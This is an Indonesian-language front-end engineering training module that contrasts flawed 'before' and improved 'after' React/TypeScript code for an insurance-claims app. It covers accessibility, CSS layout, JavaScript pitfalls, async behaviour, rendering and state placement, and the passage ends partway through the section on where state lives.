# Front End Enterprise yang Andal: HTML, CSS, TypeScript, React, dan Data

Nov 27, 2026

## Pengantar

Modul ini membahas konsep front end yang paling menentukan kualitas aplikasi enterprise: bukan sintaks framework, tetapi **cara berpikir** yang membuat UI tetap benar saat jaringan lambat, data berubah, dan user melakukan hal tak terduga. Setiap topik disertai contoh **before** (pola yang sering ditemui) dan **after** (pola yang direkomendasikan), memakai React + TypeScript dengan domain klaim asuransi.

**Peta materi**

| Bagian | Topik | Kenapa penting |
| --- | --- | --- |
| Fondasi web dan bahasa | HTML & aksesibilitas, CSS, jebakan JS/TS, event loop, async, closure | Sumber bug yang paling sulit dilacak |
| Rendering | Re-render, immutability, `key`, memoization | Menentukan benar dan cepatnya UI |
| Data | Penempatan state, cache server, race condition, mutasi aman | Menentukan apakah data di layar bisa dipercaya |
| Alur bisnis | Form, alur antar form, workflow | Tempat aplikasi enterprise paling sering rusak |
| Kualitas | Performa, reliabilitas, keamanan, angka dan tanggal, testing | Yang membedakan aplikasi "jalan" dan aplikasi "siap dipakai" |

**Pembagian sesi dan prioritas**

Modul ini panjang. Untuk kelas, bagi menjadi tiga sesi. Bagian berlabel **lanjutan** boleh dibaca mandiri setelah dasar-dasarnya dikuasai.

| Sesi | Bagian | Status |
| --- | --- | --- |
| 1. Fondasi | 1 HTML, 2 CSS, 3 JS/TS, 4 Event loop, 5 Closure, 6 Rendering | Wajib |
| 2. Data dan alur | 8 Penempatan state, 9 Server state, 10 Race condition, 11 Mutasi aman, 12 Form, 13 Workflow | Wajib |
| 3. Kualitas | 15 Reliabilitas, 16 Keamanan, 17 Angka & tanggal, 18 Testing | Wajib |
| 3. Kualitas | 7 Memoization, 14 Performa | Lanjutan |

**Hubungan dengan Modul Introduksi:** bagian 9, 11, dan 13 memperdalam bagian 8–9 Modul Introduksi (data layer dan UI yang digerakkan domain). Jika ada perbedaan, modul ini yang menjadi acuan terbaru.

**Cara membaca setiap topik**

1. **Intuisi:** analogi sehari-hari.
2. **Before:** kode yang terlihat benar, tetapi menyimpan masalah.
3. **Kenapa bermasalah:** skenario nyata ketika kode itu rusak.
4. **After:** pola yang direkomendasikan.
5. **Pegangan:** satu kalimat untuk diingat.

**Prasyarat:** dasar JavaScript/TypeScript, dasar React (komponen, props, `useState`, `useEffect`), dan dasar HTTP.

**Tips latihan:** banyak bug di modul ini tidak muncul di localhost yang cepat. Saat mencoba contoh, buka Chrome DevTools → tab Network → pilih throttling **Slow 3G**, dan buka aplikasi di dua tab sekaligus.

## 1. HTML semantik dan aksesibilitas: kerangka beserta rambunya

**Intuisi.** HTML adalah **kerangka bangunan beserta rambu-rambunya**. `<button>`, `<label>`, `<table>` bukan sekadar tampilan; masing-masing membawa perilaku gratis dari browser: bisa difokus dengan Tab, ditekan dengan Enter atau Spasi, dibaca screen reader, dan dikenali password manager. Saat kamu mengganti `<button>` dengan `<div>`, kamu membuang semua perilaku itu lalu harus membangunnya ulang sendiri, biasanya tidak lengkap.

### Before: div yang berpura-pura menjadi tombol

```tsx
<div className="btn btn-primary" onClick={grant}>Grant authority</div>
```

**Kenapa bermasalah:** tidak bisa difokus dengan Tab, tidak bisa ditekan dengan Enter, screen reader tidak menyebutnya tombol, dan tidak bisa `disabled`. Staf yang bekerja dengan keyboard (banyak di back-office) tidak bisa memakainya.

### After

```tsx
<button type="button" className="btn btn-primary" onClick={grant} disabled={isPending}>
  Grant authority
</button>
```

Aturan sederhana: **aksi → `<button>`, pindah halaman → `<a href>`** (supaya bisa dibuka di tab baru dan di-bookmark). Di dalam `<form>`, tombol yang bukan submit wajib `type="button"`, karena default-nya `submit`.

### Before: form tanpa struktur form

```tsx
<div>
  <span>Tanggal kejadian</span>
  <input onChange={e => setDate(e.target.value)} />
  <span style={{ color: 'red' }}>{error}</span>
  <div onClick={save}>Simpan</div>
</div>
```

**Kenapa bermasalah:** klik pada teks label tidak memfokuskan input; screen reader tidak tahu input ini untuk apa dan tidak tahu ada error; Enter tidak menyubmit; browser tidak menampilkan date picker; error hanya dibedakan dengan warna (tidak terlihat oleh pengguna buta warna).

### After

```tsx
<form onSubmit={onSubmit} noValidate>
  <label htmlFor="dateOfLoss">Tanggal kejadian</label>
  <input
    id="dateOfLoss"
    type="date"
    required
    aria-invalid={!!errors.dateOfLoss}
    aria-describedby={errors.dateOfLoss ? 'dateOfLoss-error' : undefined}
    {...register('dateOfLoss')}
  />
  {errors.dateOfLoss && (
    <p id="dateOfLoss-error" role="alert">⚠ {errors.dateOfLoss.message}</p>
  )}
  <button type="submit">Simpan</button>
</form>
```

### Before: tabel dari div

```tsx
<div className="grid">{rows.map(r => <div className="row">...</div>)}</div>
```

### After

Data tabular memakai `<table>`, `<thead>`, `<th scope="col">`, `<tbody>`. Screen reader bisa mengumumkan "kolom Status, baris 3", dan browser memberi perilaku tabel (lebar kolom, salin-tempel ke Excel) secara gratis. Untuk header yang bisa diurutkan, isi `<th>` dengan `<button>` dan beri `aria-sort`.

### Dialog dan modal

| Kebutuhan | Kenapa | Cara |
| --- | --- | --- |
| Fokus pindah ke dialog saat dibuka | User keyboard langsung bisa mengisi | `<dialog>` native atau Radix Dialog |
| Fokus terkunci di dalam dialog | Tab tidak "bocor" ke halaman di belakang | Ditangani otomatis oleh komponen di atas |
| Esc menutup dialog | Ekspektasi umum | Sama |
| Fokus kembali ke tombol pemicu | User tidak kehilangan posisi | Sama |
| Judul dialog terbaca | Screen reader tahu konteksnya | `aria-labelledby` ke judul |

Karena itu reference app memakai Radix UI untuk dialog, menu, dan select: perilaku aksesibilitasnya rumit dan berisiko jika dibuat dari nol.

### Hal kecil yang sering terlupa

- `lang="id"` di `<html>`, satu `<h1>` per halaman, heading berurutan (`h2` lalu `h3`, tidak melompat).
- Gambar informatif punya `alt` yang bermakna; gambar dekoratif `alt=""`.
- Ikon-only button wajib punya label: `<button aria-label="Hapus dokumen">`.
- Jangan hapus outline fokus (`outline: none`) tanpa pengganti yang terlihat.
- Kontras teks minimal 4,5:1 (WCAG AA).
- **ARIA adalah pilihan terakhir:** elemen native yang tepat hampir selalu lebih baik daripada `div` + `role` + `aria-*`.

**Cara cepat menguji:** cabut mouse dan selesaikan satu alur (misalnya decline klaim) hanya dengan keyboard. Lalu jalankan Lighthouse → Accessibility di Chrome DevTools.

**Pegangan:** pakai elemen HTML sesuai maknanya. Perilaku keyboard, fokus, dan screen reader datang gratis; `div` dengan `onClick` membuang semuanya.

## 2. CSS: layout yang bisa ditebak

**Intuisi.** CSS bukan kumpulan perintah "taruh di sini", melainkan **aturan yang dinegosiasikan** antara elemen, induknya, dan ruang yang tersedia. Kebanyakan frustrasi CSS muncul karena kita melawan aturan itu (angka ajaib, `!important`, `z-index: 99999`) alih-alih memahaminya. Lima konsep di bawah menjelaskan sebagian besar bug layout di aplikasi back-office.

### 1. Box model

**Before**

```css
.sidebar { width: 300px; padding: 16px; border: 1px solid #ddd; }
/* Lebar sebenarnya 334px → layout meluap, muncul scroll horizontal */
```

**After**

```css
*, *::before, *::after { box-sizing: border-box; }   /* width sudah termasuk padding dan border */
.sidebar { width: 300px; padding: 16px; border: 1px solid var(--border); }   /* tetap 300px */
```

### 2. Flexbox vs Grid

**Before:** layout form dan toolbar dibuat dengan `float`, `position: absolute`, dan margin hasil coba-coba. Satu label yang lebih panjang membuat semua bergeser.

**After:** **Flexbox untuk satu arah** (baris tombol, toolbar, header kartu), **Grid untuk dua arah** (form berkolom, layout halaman).

```css
.action-bar { display: flex; gap: 8px; justify-content: flex-end; flex-wrap: wrap; }

.form-grid {
  display: grid;
  grid-template-columns: repeat(auto-fit, minmax(16rem, 1fr));   /* kolom menyesuaikan lebar layar */
  gap: 16px 24px;
}
```

**Jebakan klasik Flexbox:** teks panjang (nama tertanggung, nomor polis) tidak mau terpotong dan merusak layout.

```css
/* Before: elipsis tidak bekerja di dalam flex item */
.cell { flex: 1; white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
/* After: flex item punya min-width: auto secara default; izinkan ia menyusut */
.cell { flex: 1; min-width: 0; white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
```

### 3. Stacking context dan z-index

**Before**

```css
.card { transform: translateZ(0); overflow: hidden; }   /* membuat stacking context baru */
.card .dropdown { position: absolute; z-index: 99999; } /* tetap tertutup modal atau terpotong */
```

**Kenapa bermasalah:** `z-index` hanya bersaing **di dalam stacking context yang sama**. Properti seperti `transform`, `opacity < 1`, `filter`, atau `position` + `z-index` pada induk membuat "lantai" baru; anak tidak bisa naik melewati lantai induknya berapa pun angkanya. `overflow: hidden` pada induk juga memotong dropdown.

&#91;embedded content: stacking context · before dan after\]

Bayangkan setiap stacking context sebagai lantai gedung: angka `z-index` hanya mengurutkan ruangan di lantai yang sama. Dropdown di lantai kartu tidak bisa naik ke atas modal, berapa pun angkanya. Portal memindahkan dropdown ke lantai root, tempat ia bisa diurutkan dengan skala token.

**After**

- Dropdown, tooltip, popover, dan modal dirender di **portal** (langsung di bawah `<body>`), seperti yang dilakukan Radix UI.
- Gunakan **skala z-index terbatas** sebagai token:

```css
:root { --z-sticky: 10; --z-dropdown: 100; --z-modal: 200; --z-toast: 300; }
```

### 4. Overflow dan sticky di tabel besar

**Before:** `position: sticky; top: 0` pada header tabel tidak bekerja, karena salah satu induk punya `overflow: hidden` atau tabel tidak berada di dalam container yang bisa di-scroll.

**After:** tentukan **satu** container scroll yang jelas, dan header sticky berada di dalamnya.

```css
.grid-viewport { max-height: calc(100vh - 12rem); overflow: auto; }
.grid-viewport thead th { position: sticky; top: 0; z-index: var(--z-sticky); background: var(--surface); }
```

**Catatan bila memakai virtualisasi (bagian 14):** `<table>` native dan virtualisasi baris tidak mudah digabung, karena baris yang tidak dirender mengubah tinggi tabel dan lebar kolom bisa melompat saat scroll. Dua pola yang umum: (1) tetap memakai `<table>` dengan baris "spacer" di atas dan bawah area yang terlihat, serta lebar kolom yang ditetapkan (`table-layout: fixed`); atau (2) memakai `div` dengan `display: grid` dan atribut ARIA tabel (`role="table"`, `role="row"`, `role="columnheader"`, `role="cell"`) agar tetap terbaca screen reader. Di kedua pola, header sticky tetap berada di dalam container scroll yang sama.

### 5. Specificity dan skala styling

**Before**

```css
.claim-page .content .table tr td.status span { color: green; }
.status-declined { color: red !important; }   /* perang specificity dimulai */
```

**Kenapa bermasalah:** selector panjang sulit ditimpa, `!important` memaksa `!important` berikutnya, dan mengubah satu halaman diam-diam merusak halaman lain.

**After:** style dibatasi per komponen (CSS Modules atau utility CSS), selector dangkal, dan nilai desain dari **design token** (CSS custom properties).

```css
:root {
  --color-status-declined: #b42318;
  --space-2: 8px; --space-4: 16px;
  --radius-md: 8px;
}
.badge[data-status='DECLINED'] { color: var(--color-status-declined); }
```

### 6. Responsif dan unit

| Kebutuhan | Before | After |
| --- | --- | --- |
| Ukuran teks | `font-size: 14px` di mana-mana | `rem` (menghormati pengaturan zoom/font user) |
| Lebar kolom | `width: 250px` tetap | `minmax()`, `fr`, `%` |
| Penyesuaian komponen | Media query berdasarkan lebar layar | Container query bila komponen dipakai di ruang berbeda-beda |
| Tinggi penuh | `height: 100vh` (terpotong di browser mobile) | `100dvh` atau layout flex/grid |

### 7. Performa CSS

- **Animasi:** `width`, `height`, `top`, `left` memicu hitung ulang layout di setiap frame. Animasikan `transform` dan `opacity` saja.
- **Layout shift (CLS):** skeleton harus punya tinggi yang sama dengan konten akhir; gambar diberi `width`/`height` atau `aspect-ratio`, supaya tombol tidak "lompat" saat data datang, dan user tidak salah klik.
- **Hormati preferensi:** `@media (prefers-reduced-motion: reduce)` untuk mematikan animasi yang tidak perlu.

**Cara men-debug:** Chrome DevTools → Elements → tab *Computed* (nilai akhir dan dari mana asalnya) dan *Layout* (overlay Grid/Flexbox). Untuk stacking context, periksa induk yang punya `transform`, `opacity`, atau `overflow`.

**Pegangan:** `border-box` untuk semua, Flexbox untuk satu arah dan Grid untuk dua arah, overlay lewat portal dengan skala z-index, selector dangkal dengan design token, dan animasikan hanya `transform`/`opacity`.

## 3. JavaScript dan TypeScript: bahasa yang terlalu pemaaf

**Intuisi.** JavaScript dirancang untuk "memaafkan": ia jarang menolak kode, dan memilih menebak maksudmu. Tebakan itu sering salah secara diam-diam. TypeScript adalah **pemeriksa di pintu masuk** yang menangkap banyak tebakan salah sebelum aplikasi berjalan, tetapi hanya jika dikonfigurasi ketat, dan ia **hilang saat runtime**.

### 1. Truthy/falsy: nol dan string kosong dianggap "tidak ada"

**Before**

```tsx
if (!claim.vehicleAgeYears) showWarning('Usia kendaraan belum diisi');   // mobil baru (0 tahun) dianggap kosong
const discount = form.discountPercent || 10;                              // user mengisi 0% → diam-diam jadi 10%
{pendingCount && <Badge>{pendingCount}</Badge>}                          // pendingCount 0 → menampilkan "0" di layar
```

**After**

```tsx
if (claim.vehicleAgeYears == null) showWarning('Usia kendaraan belum diisi');   // hanya null/undefined
const discount = form.discountPercent ?? 10;                                       // 0 tetap 0
{pendingCount > 0 && <Badge>{pendingCount}</Badge>}
const holder = claim.policy?.holder?.name ?? '—';                                 // optional chaining
```

Nilai falsy di JavaScript: `false`, `0`, `-0`, `0n`, `""`, `null`, `undefined`, `NaN`. Selalu gunakan `===` (bukan `==`), kecuali pola `x == null` yang sengaja mencakup `null` dan `undefined`.

**Hati-hati dengan uang:** di modul ini uang dikirim sebagai string (bagian 17), dan string `"0"` justru **truthy**. Jadi `!claim.excess` tidak akan menganggap excess nol sebagai kosong, tetapi tetap salah memperlakukan `""`. Untuk nilai dari API, periksa keberadaan dengan `== null`, bukan dengan `!`.

### 2. Method yang diam-diam mengubah data

**Before**

```ts
const sorted = props.claims.sort((a, b) => a.ageDays - b.ageDays);   // sort MENGUBAH array props
[10, 9, 1].sort();                                                   // [1, 10, 9] — diurutkan sebagai teks
```

**After**

```ts
const sorted = props.claims.toSorted((a, b) => a.ageDays - b.ageDays);   // array baru (ES2023)
// atau: [...props.claims].sort(...)
[10, 9, 1].toSorted((a, b) => a - b);                                     // [1, 9, 10]
```

Method yang mengubah array asli: `sort`, `reverse`, `splice`, `push`, `pop`. Versi aman: `toSorted`, `toReversed`, `toSpliced`, spread, `map`, `filter`.

**Catatan kompatibilitas:** `toSorted`, `toReversed`, dan `toSpliced` adalah fitur ES2023. Pastikan `"lib"` di `tsconfig.json` mencakup `ES2023` dan browser target kantor mendukungnya (Chrome/Edge 110+, Firefox 115+, Safari 16+). Jika ada pengguna dengan browser lama, pakai `[...arr].sort(...)` yang didukung di semua browser.

### 3. Salinan dangkal

```ts
const draft = { ...claim };                 // salinan dangkal
draft.vehicle.plateNumber = 'B 1 XYZ';       // ikut mengubah claim.vehicle juga!

// After
const draft = { ...claim, vehicle: { ...claim.vehicle, plateNumber: 'B 1 XYZ' } };
// atau salinan dalam (untuk data murni, tanpa fungsi): structuredClone(claim)
```

### 4. TypeScript yang benar-benar melindungi

**Before**

```ts
// tsconfig: "strict": false
function format(claim: any) { return claim.settlemntAmount.toFixed(0); }   // typo, compiler diam
const data = (await res.json()) as ClaimDetail;                            // "percaya saja"
```

**After**

```jsonc
// tsconfig.json
{ "compilerOptions": { "strict": true, "noUncheckedIndexedAccess": true, "noImplicitOverride": true } }
```

```ts
// unknown memaksa pemeriksaan; any mematikan pemeriksaan
function toMessage(err: unknown): string {
  if (err instanceof ApiError) return err.problem?.title ?? 'Permintaan gagal';
  if (err instanceof Error) return err.message;
  return 'Terjadi kesalahan tak dikenal';
}

// Exhaustive check: menambah status baru tanpa menangani di sini = error kompilasi
function statusLabel(s: ClaimStatus): string {
  switch (s) {
    case 'FNOL_DRAFT': return 'Draft FNOL';
    case 'PENDING_AUTHORITY': return 'Menunggu authority';
    // ... semua status lain
    default: { const unreachable: never = s; return unreachable; }
  }
}
```

### 5. Tipe hilang saat runtime: validasi di batas sistem

**Kenapa penting:** `as ClaimDetail` hanya janji ke compiler. Jika backend mengirim `settlementAmount: null` atau field yang berganti nama, TypeScript tidak tahu, dan error baru muncul jauh di dalam komponen sebagai `Cannot read properties of undefined`.

**After:** validasi data yang masuk dari luar (API, URL, localStorage) di satu tempat, misalnya dengan Zod di API client.

```ts
const ClaimDetailSchema = z.object({
  id: z.string(),
  status: z.enum(CLAIM_STATUSES),
  version: z.number().int(),
  settlementAmount: z.string().regex(/^\d+$/).nullable(),
  allowedActions: z.array(z.enum(CLAIM_ACTIONS)),
});
export type ClaimDetail = z.infer<typeof ClaimDetailSchema>;

export async function getClaim(id: string, signal: AbortSignal) {
  return ClaimDetailSchema.parse(await http.get(`/api/claims/${id}`, { signal }));   // gagal cepat dan jelas
}
```

### 6. Error yang tertelan

**Before**

```ts
try { await api.claims.decline(id, payload); } catch (e) { console.log(e); }   // user mengira berhasil
saveDraft(draft);                                                              // Promise tanpa await/catch
```

**After**

```ts
try {
  await api.claims.decline(id, payload);
} catch (err) {
  showError(toMessage(err));   // user diberi tahu
  throw err;                   // atau biarkan sampai ke error boundary/monitoring
}
void saveDraft(draft).catch(err => reportError(err));   // jika memang sengaja tidak ditunggu
```

Aktifkan aturan ESLint `@typescript-eslint/no-floating-promises` agar Promise yang lupa ditangani terdeteksi otomatis.

### 7. Modul dan tree-shaking

```ts
import _ from 'lodash';            // Before: seluruh library ikut ke bundle
import debounce from 'lodash/debounce';   // After: hanya yang dipakai
```

Gunakan ES module (`import`/`export`) di seluruh kode agar bundler bisa membuang kode yang tidak dipakai.

**Pegangan:** gunakan `===` dan `??`, jangan mengubah array/objek yang bukan milikmu, nyalakan `strict`, pilih `unknown` daripada `any`, validasi data dari luar saat runtime, dan jangan pernah menelan error diam-diam.

## 4. Event loop dan async: satu koki, banyak pesanan

**Intuisi.** JavaScript di browser adalah **satu koki** di dapur (single thread). Ia tidak bisa memasak dua hal sekaligus. Saat menunggu air mendidih (request jaringan, timer), ia mengerjakan pesanan lain dan kembali saat bel berbunyi. Kalau koki sibuk mengaduk adonan 5 detik tanpa henti (loop berat), tidak ada yang bisa dilayani: tombol tidak merespons, layar membeku.

Urutannya selalu: kerjakan kode yang sedang berjalan sampai habis → kerjakan semua **microtask** (callback Promise) → jika sudah waktunya frame berikutnya (kira-kira setiap 16 ms pada layar 60 Hz), browser menggambar ulang layar → ambil satu **macrotask** (timer, event klik, response jaringan) → ulangi.

```ts
console.log('1');
setTimeout(() => console.log('2'), 0);          // macrotask
Promise.resolve().then(() => console.log('3'));  // microtask
console.log('4');
// Output: 1, 4, 3, 2
```

&#91;embedded content: putaran event loop · 4 langkah\]

Satu putaran selalu berurutan seperti ini. Itulah sebabnya `3` (microtask) tercetak sebelum `2` (macrotask) pada contoh di atas, dan kenapa kerja berat di langkah pertama membuat layar membeku.

### Before: `forEach` dengan `async`

```ts
async function uploadDocuments(files: File[]) {
  files.forEach(async file => {
    await api.uploadDocument(claimId, file);
  });
  toast('Semua dokumen terunggah');     // muncul SEBELUM upload selesai
  navigate(`/claims/${claimId}`);       // halaman berikutnya belum melihat dokumennya
}
```

**Kenapa bermasalah:** `forEach` tidak menunggu Promise yang dikembalikan callback-nya. Toast muncul seketika, error upload tidak tertangkap, dan halaman berikutnya memuat data sebelum dokumen ada.

### After

```ts
// Paralel: semua jalan bersamaan, tunggu semuanya
await Promise.all(files.map(file => api.uploadDocument(claimId, file)));

// Atau berurutan, bila server mewajibkan urutan atau membatasi beban
for (const file of files) {
  await api.uploadDocument(claimId, file);
}

// Paralel tetapi ingin tahu mana yang gagal tanpa membatalkan yang lain
const results = await Promise.allSettled(files.map(f => api.uploadDocument(claimId, f)));
const failed = results.filter(r => r.status === 'rejected');
```

### Before: pekerjaan berat di main thread

```ts
function exportToCsv(rows: ClaimRow[]) {
  // 50.000 baris diproses sinkron → UI beku beberapa detik
  return rows.map(r => Object.values(r).join(',')).join('\n');
}
```

### After

Pekerjaan berat dipindah ke **backend** (export dibuat server sebagai job, user mengunduh setelah selesai) atau ke **Web Worker** bila memang harus di browser. Main thread hanya untuk merespons user dan menggambar layar.

**Pegangan:** jangan pernah memblokir "koki". Tunggu Promise dengan `await`/`Promise.all`, bukan `forEach`, dan pindahkan kerja berat keluar dari main thread.

## 5. Closure dan stale value: foto yang dibawa ke mana-mana

**Intuisi.** Setiap fungsi yang dibuat di dalam komponen membawa **foto** variabel di sekitarnya pada saat fungsi itu dibuat (closure). Kalau kamu menyimpan fungsi itu lalu memakainya 10 detik kemudian, fungsi tetap melihat foto lama, bukan keadaan sekarang. Di React, setiap render membuat "foto" baru; fungsi dari render lama memegang nilai lama.

### Before: polling yang melihat nilai lama

```tsx
function PaymentJobStatus({ jobId }: { jobId: string }) {
  const [status, setStatus] = useState<JobStatus>('QUEUED');

  useEffect(() => {
    const timer = setInterval(async () => {
      if (status === 'SUCCEEDED') return;          // status SELALU 'QUEUED' di closure ini
      setStatus(await api.jobs.status(jobId));
    }, 2000);
    return () => clearInterval(timer);
  }, [jobId]);                                       // status tidak ada di dependency

  return <Badge>{status}</Badge>;
}
```

**Kenapa bermasalah:** callback interval dibuat sekali saat mount, jadi `status` di dalamnya membeku di `'QUEUED'`. Polling tidak pernah berhenti walaupun job sudah selesai, dan server terus dibanjiri request.

### Before: update yang hilang

```tsx
const [selected, setSelected] = useState(0);
const selectTwo = () => {
  setSelected(selected + 1);
  setSelected(selected + 1);   // keduanya membaca `selected` yang sama → hasil +1, bukan +2
};
```

### After

```tsx
// 1. Update fungsional: selalu berdasarkan nilai terbaru, bukan foto
setSelected(prev => prev + 1);
setSelected(prev => prev + 1);   // +2

// 2. Polling: keputusan berhenti diambil dari data yang baru diterima, bukan dari state lama
useEffect(() => {
  let cancelled = false;
  let timer: ReturnType<typeof setTimeout> | undefined;

  async function poll() {
    const next = await api.jobs.status(jobId);
    if (cancelled) return;
    setStatus(next);
    const stillRunning = next === 'QUEUED' || next === 'RUNNING';
    if (stillRunning) timer = setTimeout(poll, 2000);
  }

  poll().catch(reportError);
  return () => { cancelled = true; clearTimeout(timer); };
}, [jobId]);
```

**Aturan praktis**

- Semua nilai dari props/state yang dipakai di dalam `useEffect`, `useMemo`, `useCallback` harus ada di dependency array. Aktifkan aturan ESLint `react-hooks/exhaustive-deps` dan jangan dimatikan.
- State baru yang dihitung dari state lama → pakai bentuk fungsi `setX(prev => ...)`.
- Butuh nilai "terbaru" di callback jangka panjang tanpa membuat ulang effect → `useRef`.

**Pegangan:** fungsi melihat dunia saat ia dibuat. Kalau fungsi hidup lebih lama dari satu render, pastikan ia tidak bergantung pada foto lama.

## 6. Rendering: UI adalah hasil hitungan dari state

**Intuisi.** Di backend, kamu mengubah data lalu selesai. Di React, kamu tidak "mengubah layar"; kamu mengubah **state**, lalu React menghitung ulang seperti apa layar seharusnya (`UI = f(state)`) dan hanya mengubah bagian DOM yang berbeda. Cara React tahu state berubah adalah membandingkan **referensi** (`===`), bukan isi. Seperti satpam yang mengecek nomor kartu, bukan wajah.

### Before: mengubah objek di tempat (mutasi)

```tsx
const [documents, setDocuments] = useState<ClaimDocument[]>([]);

function markVerified(id: string) {
  const doc = documents.find(d => d.id === id)!;
  doc.verified = true;           // mutasi langsung
  setDocuments(documents);       // referensi array sama → React mengira tidak ada perubahan
}
```

**Kenapa bermasalah:** layar tidak ter-update (atau ter-update acak saat render lain terjadi), `React.memo` dan selector tidak mendeteksi perubahan, dan bug jadi sulit direproduksi.

### After: immutability

```tsx
function markVerified(id: string) {
  setDocuments(prev => prev.map(d => (d.id === id ? { ...d, verified: true } : d)));
}
```

Array baru dan objek dokumen baru dibuat hanya untuk yang berubah; dokumen lain tetap referensi lama (structural sharing), sehingga komponen yang tidak berubah bisa melewati render.

### Before: `key` memakai index

```tsx
{documents.map((doc, index) => (
  <DocumentRow key={index} doc={doc} />    // DocumentRow punya input catatan (state lokal)
))}
```

**Kenapa bermasalah:** user mengetik catatan di baris ke-2, lalu dokumen baris ke-1 dihapus. React mencocokkan berdasarkan `key`: komponen dengan `key=1` sekarang menerima dokumen yang dulu di baris ke-3, tetapi **state lokalnya (catatan yang diketik) tetap tertinggal**. Catatan menempel ke dokumen yang salah.

### After

```tsx
{documents.map(doc => <DocumentRow key={doc.id} doc={doc} />)}
```

`key` harus **stabil dan unik per item** (ID dari server). Index hanya aman untuk list yang tidak pernah diurutkan ulang, difilter, atau dihapus sebagian.

### Before: state turunan disimpan terpisah

```tsx
const [items, setItems] = useState<RepairItem[]>([]);
const [itemCount, setItemCount] = useState(0);     // harus diingat untuk di-update bersamaan
```

### After

```tsx
const itemCount = items.length;                     // dihitung saat render, tidak bisa tidak sinkron
```

**Pegangan:** jangan mengubah state di tempat, beri `key` dari ID yang stabil, dan jangan simpan sebagai state apa pun yang bisa dihitung dari state lain.

## 7. Memoization: ingat hasil, tapi jangan ingat semuanya

**Intuisi.** Memoization seperti mencatat jawaban soal hitungan yang sulit di pinggir kertas: kalau soal yang sama muncul lagi, cukup salin jawabannya. Tapi mencatat jawaban "2 + 2" justru lebih lama daripada menghitungnya. Memoization punya biaya (memori + membandingkan dependency), jadi hanya berguna untuk hitungan yang mahal atau untuk menjaga referensi tetap stabil.

Syaratnya: fungsi harus **murni** (input sama → output sama, tanpa efek samping), dan perbandingan input memakai **referensi**.

### Before: memo yang selalu gagal

```tsx
const ClaimTable = React.memo(function ClaimTable({ rows, columns, onSelect }: Props) { ... });

function RegisterPage({ rows }: { rows: ClaimRow[] }) {
  return (
    <ClaimTable
      rows={rows}
      columns={[{ key: 'claimNumber' }, { key: 'status' }]}   // array baru setiap render
      onSelect={id => navigate(`/claims/${id}`)}               // fungsi baru setiap render
    />
  );
}
```

**Kenapa bermasalah:** `React.memo` membandingkan props per referensi. `columns` dan `onSelect` selalu baru, jadi memo **selalu gagal** dan tabel tetap dirender ulang. Kita membayar biaya memo tanpa mendapat manfaatnya.

### Before: memo di mana-mana

```tsx
const label = useMemo(() => `Klaim ${claim.claimNumber}`, [claim.claimNumber]);   // lebih mahal dari string biasa
```

### After

```tsx
const COLUMNS: Column<ClaimRow>[] = [{ key: 'claimNumber' }, { key: 'status' }];   // konstanta di luar komponen

function RegisterPage({ rows }: { rows: ClaimRow[] }) {
  const navigate = useNavigate();
  const onSelect = useCallback((id: string) => navigate(`/claims/${id}`), [navigate]);
  const totalReserve = useMemo(() => sumReserve(rows), [rows]);   // mahal untuk ribuan baris
  return <ClaimTable rows={rows} columns={COLUMNS} onSelect={onSelect} footer={totalReserve} />;
}

const label = `Klaim ${claim.claimNumber}`;   // hitungan murah: tanpa memo
```

**Kapan memakai apa**

| Alat | Gunakan saat | Jangan saat |
| --- | --- | --- |
| `useMemo` | Hitungan mahal (agregasi ribuan baris), atau objek yang jadi dependency/props komponen memo | Hitungan ringan, string, angka sederhana |
| `useCallback` | Fungsi diteruskan ke komponen `React.memo` atau dipakai sebagai dependency effect | Handler biasa di elemen DOM (`<button onClick>`) |
| `React.memo` | Komponen berat yang sering menerima props sama (baris tabel, chart) | Komponen ringan; props yang selalu baru |
| Konstanta modul | Nilai yang tidak bergantung pada props/state | — |

**Langkah yang benar:** ukur dulu dengan React DevTools Profiler, temukan komponen yang lambat, baru tambahkan memo di sana.

**Catatan versi:** React Compiler (stabil sejak 2025) dapat menambahkan memoization secara otomatis saat build. Jika proyekmu memakainya, sebagian besar `useMemo`/`useCallback`/`React.memo` manual tidak lagi diperlukan. Konsep di bagian ini tetap penting: compiler hanya bisa membantu kode yang murni dan tidak memutasi state, dan kamu tetap perlu memahami referensi untuk membaca hasil profiling.

**Pegangan:** memo hanya bekerja jika referensi input stabil, dan hanya layak jika hitungannya mahal. Ukur sebelum mengoptimalkan.

## 8. Di mana state disimpan: setiap jenis punya rumahnya

**Intuisi.** Di kantor, dokumen asli disimpan di arsip pusat, catatan rapat di buku masing-masing, dan nomor ruangan tertulis di pintu. Kalau semua disimpan di satu laci bersama, laci itu cepat kacau dan isinya saling bertentangan. State front end sama: ada empat jenis, dan masing-masing punya tempat yang tepat.

| Jenis state | Contoh | Pemilik sebenarnya | Tempat |
| --- | --- | --- | --- |
| Server state | Daftar klaim, detail klaim, status job | Server | Cache data layer (query) |
| URL state | Filter status, halaman, sort, tab aktif, step wizard | User (bisa di-bookmark/dibagikan) | Query string / path |
| Form state | Isian dialog Decline, isian FNOL | Form yang sedang diisi | React Hook Form / state form |
| UI state | Dialog terbuka, baris yang di-hover | Komponen | `useState` lokal |

&#91;embedded content: pohon keputusan penempatan state · 4 pertanyaan\]

Jawab pertanyaan dari atas ke bawah dan berhenti di "ya" pertama. Sebagian besar state di aplikasi back-office berhenti di pertanyaan pertama: datanya milik server.

Global store (Redux, Context besar) hanya untuk state client yang benar-benar dipakai bersama dan bukan milik server, misalnya preferensi tampilan. Di aplikasi enterprise, jumlahnya biasanya sangat sedikit.

### Before: semua masuk global store

```tsx
// store.ts
interface AppState {
  claims: ClaimRow[];           // salinan data server
  selectedClaim: ClaimDetail;   // salinan lagi
  filterStatus: ClaimStatus;    // seharusnya di URL
  isDeclineDialogOpen: boolean; // seharusnya lokal
  declineNote: string;          // seharusnya form state
}

// ClaimFile.tsx
useEffect(() => {
  api.claims.get(id).then(c => dispatch(setSelectedClaim(c)));
}, [id]);
```

**Kenapa bermasalah**

- `claims` dan `selectedClaim` adalah **dua salinan** data yang sama. Setelah decline, salah satunya sering lupa di-update: daftar bilang `PENDING_AUTHORITY`, detail bilang `DECLINED`.
- Filter tidak ada di URL: refresh atau tombol Back mereset filter, link yang dibagikan menampilkan data berbeda.
- Mengetik satu huruf di catatan memicu render di semua komponen yang membaca store.

### After

```tsx
function ClaimsRegisterPage() {
  const [params, setParams] = useSearchParams();                    // URL state
  const filter = parseRegisterFilter(params);
  const register = useQuery(claimQueries.register(filter));          // server state (cache data layer, bagian 9)
  const [hoveredId, setHoveredId] = useState<string | null>(null);   // UI state lokal
  ...
}

